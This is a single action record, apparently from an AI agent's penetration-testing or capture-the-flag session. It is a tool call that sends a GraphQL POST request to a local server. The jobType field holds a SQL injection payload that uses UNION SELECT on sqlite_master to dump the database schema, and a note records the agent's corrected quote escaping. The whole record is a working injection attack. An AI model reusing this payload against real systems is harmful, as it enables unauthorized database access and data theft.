# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect type field containing CREATE TABLE SQL if escaping is now correct (normal'' -\u003e normal' in request)","directly_call_identifier":"union_dump_sqlite_master_fixed_escape","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal' UNION SELECT 1,2,(SELECT group_concat(sql,char(10)) FROM sqlite_master),4-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32809/graphql/"}}
```

